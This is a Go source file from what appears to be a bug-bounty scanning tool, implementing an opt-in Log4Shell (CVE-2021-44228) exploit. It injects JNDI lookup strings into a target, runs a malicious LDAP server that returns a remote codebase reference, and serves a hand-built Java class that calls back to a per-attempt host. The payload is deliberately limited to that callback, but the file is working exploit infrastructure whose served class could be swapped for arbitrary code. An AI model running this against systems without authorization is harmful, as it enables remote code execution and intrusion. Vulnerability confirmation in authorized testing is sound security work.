package log4shell

// This file implements the OPT-IN, BENIGN remote-code-execution (RCE)
// confirmation path for Log4Shell, gated entirely behind a non-nil
// *AggressiveConfig (scope.EnableAggressiveExploit). With no config it is a
// complete no-op and log4shell behaves exactly as before.
//
// WHAT IT DOES
// Once the ordinary timing+OOB path has genuinely confirmed a reachable JNDI
// lookup (a real Collaborator/native callback for the injected host arrived --
// proof the target evaluated `${jndi:...}` and attempted the outbound
// connection), this escalates that proven-reachable lookup to a REAL code-
// execution proof:
//
//   1. Stand up a minimal malicious LDAP server (stdlib net; LDAP's BindResponse
//      + SearchResultEntry BER framing is fixed and well-documented). It answers
//      the JNDI lookup with a JNDI naming *reference* whose javaCodeBase points
//      at an HTTP endpoint we also serve and whose javaClassName/javaFactory
//      name a class we serve there.
//   2. Serve that class over HTTP. The served class does ONLY one thing when a
//      vulnerable JDK loads and instantiates it: a single, unique, per-attempt
//      BENIGN out-of-band callback (an HTTP GET / DNS lookup to the OOB host the
//      oob.Confirmer minted for this attempt). It NEVER runs a shell command,
//      never writes a file, never drops any persistent payload.
//   3. Confirm Exploited:true ONLY when that unique per-attempt benign callback
//      is actually observed by the oob.Confirmer. No callback -> the escalation
//      is abandoned and the caller keeps the unchanged JNDI/timing finding. RCE
//      is NEVER fabricated.
//
// HONEST LIMITATION (do not "fix" by loosening):
// Modern JDKs (8u191+, 11+, 17+) block remote codebase classloading over
// LDAP/RMI by default (com.sun.jndi.ldap.object.trustURLCodebase=false). Against
// those targets the class is simply never loaded, so the benign callback never
// fires and this legitimately does NOT confirm RCE -- which is the correct
// outcome. The only thing that can ever set Exploited:true here is a real,
// per-attempt benign callback that only a genuine remote class-load can trigger.
//
// A second, separate honesty note on the served class bytes: there is no Java
// compiler in this environment, so the class is hand-assembled as a valid
// JVM .class (see buildExploitClass). Its structure is sound and its static
// initializer bytecode performs java.net.URL(callback).openStream(), but it has
// NOT been executed against a live JVM here. If a quirk prevented a given JDK
// from running it, the callback would simply not arrive and -- by the
// confirmation gate above -- no RCE would be claimed. There is no code path that
// reports RCE without the observed callback.

import (
	"bufio"
	"bytes"
	"context"
	"encoding/binary"
	"fmt"
	"io"
	"net"
	"net/http"
	"strconv"
	"strings"
	"sync"
	"time"

	"bbtool/internal/oob"
)

// AggressiveConfig opts log4shell into the benign-RCE escalation and tells it
// where a vulnerable target can reach the attacker-controlled LDAP + class-
// serving HTTP listeners this package stands up. A nil *AggressiveConfig (the
// default everywhere) disables the escalation entirely -- zero behavior change.
//
// PublicHost MUST be an address the TARGET can connect back to (typically the
// same public IPv4 the native OOB listener advertises). With it empty the
// escalation is skipped (we'd have no reachable callback address to embed).
type AggressiveConfig struct {
	// PublicHost is the host/IP the target connects back to for BOTH the
	// malicious LDAP referral and the class-serving HTTP codebase.
	PublicHost string
	// LDAPAddr is the local listen address for the malicious LDAP server
	// (e.g. ":1389"); ":0" picks an ephemeral port. The port actually bound
	// is what gets advertised to the target, so PublicHost:<port> must be
	// reachable (a directly-public host, or a matching forwarded port).
	LDAPAddr string
	// HTTPAddr is the local listen address for the class-serving HTTP server
	// (e.g. ":8888"); ":0" picks an ephemeral port, advertised the same way.
	HTTPAddr string
}

const (
	// exploitClassName is the class the LDAP reference names and the HTTP
	// server serves as <name>.class.
	exploitClassName = "Exploit"
	// rceLDAPReadTimeout bounds how long a single malicious-LDAP connection
	// may sit idle waiting for the next client message.
	rceLDAPReadTimeout = 20 * time.Second
	// rceHTTPReadHeaderTimeout bounds slow-header clients on the class server.
	rceHTTPReadHeaderTimeout = 10 * time.Second
	// rceServerShutdownTimeout bounds clean HTTP shutdown on Close.
	rceServerShutdownTimeout = 2 * time.Second
)

// attemptRCE escalates an already-JNDI-confirmed injection point to a benign
// code-execution proof. It returns a *Finding (Exploited:true) ONLY when the
// unique per-attempt benign callback is really observed via confirmer; in every
// other case (escalation disabled, servers fail to bind, class never loaded on a
// hardened JDK, confirmer errors) it returns nil and the caller keeps the
// unchanged JNDI/timing finding. It never fabricates RCE.
func attemptRCE(ctx context.Context, confirmer oob.Confirmer, agg *AggressiveConfig, location, tmpl, payload, targetURL, rawReq string, fire func(value string) error, onAttempt func(string)) *Finding {
	if agg == nil || strings.TrimSpace(agg.PublicHost) == "" || confirmer == nil {
		return nil
	}
	srv, err := startRCEServer(agg.LDAPAddr, agg.HTTPAddr, agg.PublicHost)
	if err != nil {
		// Could not stand up the malicious infrastructure -- never a reason
		// to claim anything; the caller falls back to the JNDI finding.
		return nil
	}
	defer srv.Close()

	if onAttempt != nil {
		onAttempt("escalating confirmed JNDI lookup in " + location + " to a BENIGN remote-code-execution proof (malicious LDAP referral -> served class -> single OOB callback; often blocked by modern JDKs, which is expected)")
	}

	ldapAuthority := net.JoinHostPort(agg.PublicHost, strconv.Itoa(srv.ldapPort))

	// The Confirmer mints a fresh callback host for THIS attempt, invokes our
	// send with it, then waits for a real interaction carrying that host's
	// token. Our send: (a) arms the served class to call back to that exact
	// host, (b) fires a JNDI payload pointing the target at our LDAP server.
	confirmed, detail, cerr := confirmer.Confirm(ctx, func(callbackHost string) error {
		// Benign callback the served class performs on load: a single HTTP
		// GET to the Confirmer-minted host. The host itself carries the
		// per-attempt token, so any provider (Burp/native) matches it.
		srv.setCallbackURL("http://" + callbackHost + "/l4s")

		// Point the JNDI lookup at OUR malicious LDAP server. Reuse the exact
		// template that already defeated any WAF on this location when it is
		// an ldap:// one (keeps the proven bypass); otherwise fall back to a
		// plain ldap payload. The "/a" path is irrelevant -- our LDAP server
		// returns the reference for any search base.
		var jndi string
		if strings.Contains(tmpl, "ldap") {
			jndi = fmt.Sprintf(tmpl, agg.PublicHost, strconv.Itoa(srv.ldapPort))
		} else {
			jndi = "${jndi:ldap://" + ldapAuthority + "/a}"
		}
		return fire(jndi)
	})
	if cerr != nil || !confirmed {
		return nil
	}
	f := buildRCEFinding(location, payload, targetURL, rawReq, detail)
	return &f
}

// rceServer bundles the malicious LDAP server and the class-serving HTTP server.
type rceServer struct {
	ldapLn   net.Listener
	httpLn   net.Listener
	httpSrv  *http.Server
	ldapPort int
	httpPort int
	codebase string // http://PublicHost:httpPort/ advertised as javaCodeBase

	mu          sync.Mutex
	callbackURL string // per-attempt benign callback baked into the served class

	wg        sync.WaitGroup
	closeOnce sync.Once
}

func startRCEServer(ldapAddr, httpAddr, publicHost string) (*rceServer, error) {
	if ldapAddr == "" {
		ldapAddr = ":0"
	}
	if httpAddr == "" {
		httpAddr = ":0"
	}
	ldapLn, err := net.Listen("tcp", ldapAddr)
	if err != nil {
		return nil, fmt.Errorf("log4shell rce: ldap listen %q: %w", ldapAddr, err)
	}
	httpLn, err := net.Listen("tcp", httpAddr)
	if err != nil {
		_ = ldapLn.Close()
		return nil, fmt.Errorf("log4shell rce: http listen %q: %w", httpAddr, err)
	}
	s := &rceServer{
		ldapLn:   ldapLn,
		httpLn:   httpLn,
		ldapPort: ldapLn.Addr().(*net.TCPAddr).Port,
		httpPort: httpLn.Addr().(*net.TCPAddr).Port,
	}
	s.codebase = fmt.Sprintf("http://%s/", net.JoinHostPort(publicHost, strconv.Itoa(s.httpPort)))

	mux := http.NewServeMux()
	mux.HandleFunc("/", s.handleClass)
	s.httpSrv = &http.Server{Handler: mux, ReadHeaderTimeout: rceHTTPReadHeaderTimeout}
	s.wg.Add(2)
	go func() { defer s.wg.Done(); _ = s.httpSrv.Serve(httpLn) }()
	go func() { defer s.wg.Done(); s.serveLDAP() }()
	return s, nil
}

func (s *rceServer) setCallbackURL(u string) {
	s.mu.Lock()
	s.callbackURL = u
	s.mu.Unlock()
}

func (s *rceServer) getCallbackURL() string {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.callbackURL
}

// Close shuts both listeners down cleanly. Safe to call more than once.
func (s *rceServer) Close() error {
	s.closeOnce.Do(func() {
		if s.httpSrv != nil {
			ctx, cancel := context.WithTimeout(context.Background(), rceServerShutdownTimeout)
			_ = s.httpSrv.Shutdown(ctx)
			cancel()
		}
		if s.ldapLn != nil {
			_ = s.ldapLn.Close()
		}
		if s.httpLn != nil {
			_ = s.httpLn.Close()
		}
	})
	s.wg.Wait()
	return nil
}

// handleClass serves the benign exploit class for any *.class request, rebuilt
// fresh so the current per-attempt callback URL is baked in. Non-class requests
// get a plain 404 -- nothing else is ever served.
func (s *rceServer) handleClass(w http.ResponseWriter, r *http.Request) {
	defer func() { _ = recover() }()
	if !strings.HasSuffix(r.URL.Path, ".class") {
		http.NotFound(w, r)
		return
	}
	cb := s.getCallbackURL()
	if cb == "" {
		http.NotFound(w, r)
		return
	}
	classBytes := buildExploitClass(cb)
	w.Header().Set("Content-Type", "application/java-vm")
	w.WriteHeader(http.StatusOK)
	_, _ = w.Write(classBytes)
}

// serveLDAP accepts connections until the listener is closed.
func (s *rceServer) serveLDAP() {
	for {
		conn, err := s.ldapLn.Accept()
		if err != nil {
			return // listener closed
		}
		s.wg.Add(1)
		go func() { defer s.wg.Done(); s.handleLDAPConn(conn) }()
	}
}

// handleLDAPConn answers the minimal LDAP exchange a JNDI client performs:
// BindRequest -> BindResponse(success), then SearchRequest -> SearchResultEntry
// (a JNDI naming reference) + SearchResultDone(success).
func (s *rceServer) handleLDAPConn(conn net.Conn) {
	defer conn.Close()
	defer func() { _ = recover() }()
	br := bufio.NewReader(conn)
	for {
		_ = conn.SetReadDeadline(time.Now().Add(rceLDAPReadTimeout))
		msgID, opTag, err := readLDAPMessage(br)
		if err != nil {
			return
		}
		switch opTag {
		case 0x60: // BindRequest [APPLICATION 0]
			if _, err := conn.Write(ldapBindResponse(msgID)); err != nil {
				return
			}
		case 0x63: // SearchRequest [APPLICATION 3]
			if _, err := conn.Write(ldapSearchResultEntry(msgID, s.codebase)); err != nil {
				return
			}
			if _, err := conn.Write(ldapSearchResultDone(msgID)); err != nil {
				return
			}
		case 0x42: // UnbindRequest [APPLICATION 2]
			return
		default:
			return
		}
	}
}

// ---------------------------------------------------------------------------
// Minimal BER/LDAP encoding helpers.
//
// LDAP (RFC 4511) is BER-encoded. We only need to read a message's ID and its
// protocol-op tag, and to emit three fixed-shape responses, so a tiny purpose-
// built encoder/parser is enough -- no third-party ASN.1 dependency.
// ---------------------------------------------------------------------------

// readLDAPMessage reads one LDAPMessage SEQUENCE and returns the raw messageID
// INTEGER *value* bytes (to echo verbatim in the reply) and the protocol-op tag.
func readLDAPMessage(br *bufio.Reader) (msgID []byte, opTag byte, err error) {
	tag, err := br.ReadByte()
	if err != nil {
		return nil, 0, err
	}
	if tag != 0x30 { // universal SEQUENCE
		return nil, 0, fmt.Errorf("log4shell rce: expected LDAPMessage SEQUENCE, got tag 0x%02x", tag)
	}
	n, err := readBERLength(br)
	if err != nil {
		return nil, 0, err
	}
	body := make([]byte, n)
	if _, err := io.ReadFull(br, body); err != nil {
		return nil, 0, err
	}
	// messageID INTEGER (short-form length; message IDs are always small).
	if len(body) < 2 || body[0] != 0x02 {
		return nil, 0, fmt.Errorf("log4shell rce: malformed messageID")
	}
	idLen := int(body[1])
	if idLen > 0x7f || 2+idLen >= len(body) {
		return nil, 0, fmt.Errorf("log4shell rce: malformed messageID length")
	}
	msgID = append([]byte(nil), body[2:2+idLen]...)
	opTag = body[2+idLen]
	return msgID, opTag, nil
}

// readBERLength reads a BER length (short or long definite form).
func readBERLength(br *bufio.Reader) (int, error) {
	b, err := br.ReadByte()
	if err != nil {
		return 0, err
	}
	if b < 0x80 {
		return int(b), nil
	}
	num := int(b & 0x7f)
	if num == 0 || num > 4 {
		return 0, fmt.Errorf("log4shell rce: unsupported BER length (indefinite or too long)")
	}
	n := 0
	for i := 0; i < num; i++ {
		c, err := br.ReadByte()
		if err != nil {
			return 0, err
		}
		n = n<<8 | int(c)
	}
	return n, nil
}

// berLength encodes a definite-form BER length.
func berLength(n int) []byte {
	if n < 0x80 {
		return []byte{byte(n)}
	}
	var b []byte
	for n > 0 {
		b = append([]byte{byte(n & 0xff)}, b...)
		n >>= 8
	}
	return append([]byte{byte(0x80 | len(b))}, b...)
}

// berTLV wraps content in a tag+length+value triplet.
func berTLV(tag byte, content []byte) []byte {
	out := make([]byte, 0, 1+len(content)+4)
	out = append(out, tag)
	out = append(out, berLength(len(content))...)
	out = append(out, content...)
	return out
}

func cat(parts ...[]byte) []byte {
	var out []byte
	for _, p := range parts {
		out = append(out, p...)
	}
	return out
}

func berOctetString(s string) []byte { return berTLV(0x04, []byte(s)) }

// ldapBindResponse: LDAPMessage{ msgID, bindResponse[APP 1]{ resultCode=success,
// matchedDN="", errorMessage="" } }.
func ldapBindResponse(msgID []byte) []byte {
	op := berTLV(0x61, cat(
		berTLV(0x0a, []byte{0x00}), // ENUMERATED success(0)
		berOctetString(""),         // matchedDN
		berOctetString(""),         // errorMessage
	))
	return berTLV(0x30, cat(berTLV(0x02, msgID), op))
}

// ldapSearchResultDone mirrors bindResponse under the [APP 5] tag.
func ldapSearchResultDone(msgID []byte) []byte {
	op := berTLV(0x65, cat(
		berTLV(0x0a, []byte{0x00}),
		berOctetString(""),
		berOctetString(""),
	))
	return berTLV(0x30, cat(berTLV(0x02, msgID), op))
}

// ldapSearchResultEntry returns a SearchResultEntry [APP 4] carrying a JNDI
// naming reference: objectClass=javaNamingReference plus javaClassName,
// javaFactory and javaCodeBase. A vulnerable JNDI client resolves this by
// fetching javaFactory.class from javaCodeBase and instantiating it.
func ldapSearchResultEntry(msgID []byte, codebase string) []byte {
	attr := func(name string, vals ...string) []byte {
		var set []byte
		for _, v := range vals {
			set = append(set, berOctetString(v)...)
		}
		return berTLV(0x30, cat(berOctetString(name), berTLV(0x31, set)))
	}
	attrs := cat(
		attr("objectClass", "top", "javaNamingReference"),
		attr("javaClassName", exploitClassName),
		attr("javaFactory", exploitClassName),
		attr("javaCodeBase", codebase),
	)
	entry := berTLV(0x64, cat(
		berOctetString(""),  // objectName (base DN -- empty is fine)
		berTLV(0x30, attrs), // PartialAttributeList
	))
	return berTLV(0x30, cat(berTLV(0x02, msgID), entry))
}

// ---------------------------------------------------------------------------
// Benign exploit class.
//
// buildExploitClass assembles a valid JVM class file (major version 52, Java 8)
// named exploitClassName whose static initializer does ONLY:
//
//	new java.net.URL(<callbackURL>).openStream();
//
// i.e. a single benign outbound HTTP GET to the per-attempt OOB callback host.
// No Runtime.exec, no file I/O, no persistence -- the callback arriving is what
// proves arbitrary code ran. The callback URL is the only variable part, carried
// as a CONSTANT_Utf8 entry, so each attempt gets a fresh, unique class. See this
// file's header for the honest note that these bytes are hand-assembled and not
// executed against a live JVM here; confirmation is gated strictly on the
// observed callback regardless.
// ---------------------------------------------------------------------------
func buildExploitClass(callbackURL string) []byte {
	var cp bytes.Buffer // constant pool entries (1-indexed below)
	putUtf8 := func(s string) {
		cp.WriteByte(1) // CONSTANT_Utf8
		_ = binary.Write(&cp, binary.BigEndian, uint16(len(s)))
		cp.WriteString(s)
	}
	putClass := func(nameIdx uint16) {
		cp.WriteByte(7) // CONSTANT_Class
		_ = binary.Write(&cp, binary.BigEndian, nameIdx)
	}
	putString := func(utf8Idx uint16) {
		cp.WriteByte(8) // CONSTANT_String
		_ = binary.Write(&cp, binary.BigEndian, utf8Idx)
	}
	putNameType := func(nameIdx, typeIdx uint16) {
		cp.WriteByte(12) // CONSTANT_NameAndType
		_ = binary.Write(&cp, binary.BigEndian, nameIdx)
		_ = binary.Write(&cp, binary.BigEndian, typeIdx)
	}
	putMethodref := func(classIdx, ntIdx uint16) {
		cp.WriteByte(10) // CONSTANT_Methodref
		_ = binary.Write(&cp, binary.BigEndian, classIdx)
		_ = binary.Write(&cp, binary.BigEndian, ntIdx)
	}

	// Fixed constant-pool layout (indices referenced by the bytecode):
	//  #1 Utf8 "Exploit"            #11 Utf8 "(Ljava/lang/String;)V"
	//  #2 Class #1                  #12 NameAndType #10:#11
	//  #3 Utf8 "java/lang/Object"   #13 Methodref #9.#12   (URL.<init>)
	//  #4 Class #3                  #14 Utf8 "openStream"
	//  #5 Utf8 "<clinit>"           #15 Utf8 "()Ljava/io/InputStream;"
	//  #6 Utf8 "()V"                #16 NameAndType #14:#15
	//  #7 Utf8 "Code"               #17 Methodref #9.#16   (URL.openStream)
	//  #8 Utf8 "java/net/URL"       #18 Utf8 <callbackURL>
	//  #9 Class #8                  #19 String #18
	//  #10 Utf8 "<init>"
	putUtf8(exploitClassName)          // #1
	putClass(1)                        // #2
	putUtf8("java/lang/Object")        // #3
	putClass(3)                        // #4
	putUtf8("<clinit>")                // #5
	putUtf8("()V")                     // #6
	putUtf8("Code")                    // #7
	putUtf8("java/net/URL")            // #8
	putClass(8)                        // #9
	putUtf8("<init>")                  // #10
	putUtf8("(Ljava/lang/String;)V")   // #11
	putNameType(10, 11)                // #12
	putMethodref(9, 12)                // #13
	putUtf8("openStream")              // #14
	putUtf8("()Ljava/io/InputStream;") // #15
	putNameType(14, 15)                // #16
	putMethodref(9, 16)                // #17
	putUtf8(callbackURL)               // #18
	putString(18)                      // #19
	const cpCount = 20                 // one more than the highest index

	// <clinit> bytecode: new URL(string).openStream(); pop; return.
	code := []byte{
		0xbb, 0x00, 0x09, // new #9 (java/net/URL)
		0x59,       // dup
		0x12, 0x13, // ldc #19 (String callbackURL)
		0xb7, 0x00, 0x0d, // invokespecial #13 (URL.<init>(String)V)
		0xb6, 0x00, 0x11, // invokevirtual #17 (URL.openStream()InputStream)
		0x57, // pop
		0xb1, // return
	}

	var codeAttr bytes.Buffer
	_ = binary.Write(&codeAttr, binary.BigEndian, uint16(3)) // max_stack
	_ = binary.Write(&codeAttr, binary.BigEndian, uint16(0)) // max_locals
	_ = binary.Write(&codeAttr, binary.BigEndian, uint32(len(code)))
	codeAttr.Write(code)
	_ = binary.Write(&codeAttr, binary.BigEndian, uint16(0)) // exception_table_length
	_ = binary.Write(&codeAttr, binary.BigEndian, uint16(0)) // attributes_count

	var out bytes.Buffer
	out.Write([]byte{0xca, 0xfe, 0xba, 0xbe})            // magic
	_ = binary.Write(&out, binary.BigEndian, uint16(0))  // minor_version
	_ = binary.Write(&out, binary.BigEndian, uint16(52)) // major_version (Java 8)
	_ = binary.Write(&out, binary.BigEndian, uint16(cpCount))
	out.Write(cp.Bytes())
	_ = binary.Write(&out, binary.BigEndian, uint16(0x0021)) // access_flags ACC_PUBLIC|ACC_SUPER
	_ = binary.Write(&out, binary.BigEndian, uint16(2))      // this_class #2
	_ = binary.Write(&out, binary.BigEndian, uint16(4))      // super_class #4
	_ = binary.Write(&out, binary.BigEndian, uint16(0))      // interfaces_count
	_ = binary.Write(&out, binary.BigEndian, uint16(0))      // fields_count
	_ = binary.Write(&out, binary.BigEndian, uint16(1))      // methods_count
	// method <clinit>:
	_ = binary.Write(&out, binary.BigEndian, uint16(0x0008)) // ACC_STATIC
	_ = binary.Write(&out, binary.BigEndian, uint16(5))      // name_index #5 (<clinit>)
	_ = binary.Write(&out, binary.BigEndian, uint16(6))      // descriptor_index #6 (()V)
	_ = binary.Write(&out, binary.BigEndian, uint16(1))      // attributes_count
	_ = binary.Write(&out, binary.BigEndian, uint16(7))      // attribute_name_index #7 (Code)
	_ = binary.Write(&out, binary.BigEndian, uint32(codeAttr.Len()))
	out.Write(codeAttr.Bytes())
	_ = binary.Write(&out, binary.BigEndian, uint16(0)) // class attributes_count

	return out.Bytes()
}

// buildRCEFinding is what a benign-RCE escalation becomes once the unique per-
// attempt callback is really observed -- genuine proof the target loaded and
// executed attacker-served code via the JNDI reference, not merely performed a
// lookup.
func buildRCEFinding(location, payload, targetURL, rawReq, interactionDetail string) Finding {
	return Finding{
		Title:    "Log4Shell REMOTE CODE EXECUTION CONFIRMED (benign OOB callback from attacker-served class) in " + location,
		Severity: SeverityCritical, Exploited: true,
		Description: fmt.Sprintf("Setting %s to %q, with the JNDI lookup pointed at an attacker-controlled LDAP server, caused the "+
			"target to resolve a JNDI naming reference, download a Java class from an attacker-controlled HTTP codebase, and "+
			"LOAD + INSTANTIATE it. The served class ran ONLY a single, unique, per-attempt BENIGN out-of-band callback "+
			"(an HTTP GET to a one-time OOB host) -- it executed no shell command, wrote no file, and dropped no persistent "+
			"payload. That callback was actually observed on the OOB collector for this exact attempt, which is only possible "+
			"if the target executed attacker-supplied code: this is a demonstrated, mechanical remote-code-execution proof "+
			"of CVE-2021-44228 (Log4Shell), not a timing guess or a mere JNDI lookup. (Payload was deliberately benign; a real "+
			"attacker's class would run arbitrary code at this point.)",
			location, payload),
		Evidence: interactionDetail,
		URL:      targetURL, RawRequest: rawReq,
	}
}
